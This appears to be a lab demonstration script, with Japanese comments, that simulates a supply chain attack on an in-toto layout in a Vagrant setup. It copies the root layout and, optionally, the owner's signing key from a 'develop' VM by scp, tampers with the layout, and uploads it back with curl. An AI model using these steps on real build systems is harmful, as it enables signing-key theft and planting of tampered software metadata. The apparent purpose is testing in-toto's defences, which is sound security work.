#!/bin/bash
# 実行権限：chmod +x attack_intoto_surreptitious_changes.sh
set -e

DEVELOP_LAYOUT=/home/vagrant/scudo/suppliers_repo/layout_file
ATTACKER_LAYOUT=/home/vagrant/scudo/attacker
LAYOUT_KEY=/home/vagrant/scudo/in_toto/demo/owner_ecu01
# T01_DEV="/dev/pts/0"

# develop VM で正規Layout fileの中身を確認
echo ">>    developでLayout fileの内容を確認します。"
ssh vagrant@develop "
    echo '>>    [通知] $(date) : VM02からスクリプト実行'; 
    cd /home/vagrant/scudo;
    python3 check_metadata.py --layout > script.log 2>&1;
"
read -p ">>    Enterキーを押すと次の処理に進みます。"

# 鍵流出の有無で処理を分ける
if [ $# -eq 0 ]; then
    # develop VMから正規のroot.layoutを取得
    echo ">>    develop VMからroot.layoutを取得"
    scp vagrant@develop:${DEVELOP_LAYOUT}/root.layout ${ATTACKER_LAYOUT}/ecu01/

    echo ">>    取得したroot.layoutを改ざん(鍵なし)"    
    python3 ecu01/surreptitious_changes_layout.py

elif [ "$1" = "--key-compromise-layout" ]; then
    # develop VMから正規のroot.layoutと鍵を取得
    echo ">>    develop VMからroot.layoutと鍵を取得"
    scp vagrant@develop:${DEVELOP_LAYOUT}/root.layout ${ATTACKER_LAYOUT}/ecu01/
    scp vagrant@develop:${LAYOUT_KEY}/ecu01 ${ATTACKER_LAYOUT}/ecu01/key

    echo ">>    取得したroot.layoutを改ざん(鍵あり)"
    python3 ecu01/surreptitious_changes_layout.py comp_key
else
    echo ">>    存在しない引数です：$1"
    exit 1
fi

# develop VMに改ざん済みroot.layoutを格納
echo ">>    developに改ざんしたroot.layoutを格納"
# scp ${ATTACKER_LAYOUT}/root.layout vagrant@develop:${DEVELOP_LAYOUT}/
curl -F "file=@${ATTACKER_LAYOUT}/root.layout" \
     -F "path=suppliers_repo/layout_file/"  http://develop:8000/upload

# develop VM で改ざん済みLayout fileの中身を確認
echo ">>    developで改ざんしたLayout fileの内容を確認します。"
ssh vagrant@develop "
    echo '>>    [通知] $(date) : VM02からスクリプト実行';
    cd /home/vagrant/scudo;
    python3 check_metadata.py --layout > script.log 2>&1;
"
# read -p ">>    Enterキーを押すと次の処理に進みます。"

# # develop VM でStepをリモート実行
# echo ">>    develop VM でStepをリモート実行"
# ssh vagrant@develop "
#     cd /home/vagrant/scudo;
#     chmod +x run_intoto.sh;  
#     ./run_intoto.sh;
# "
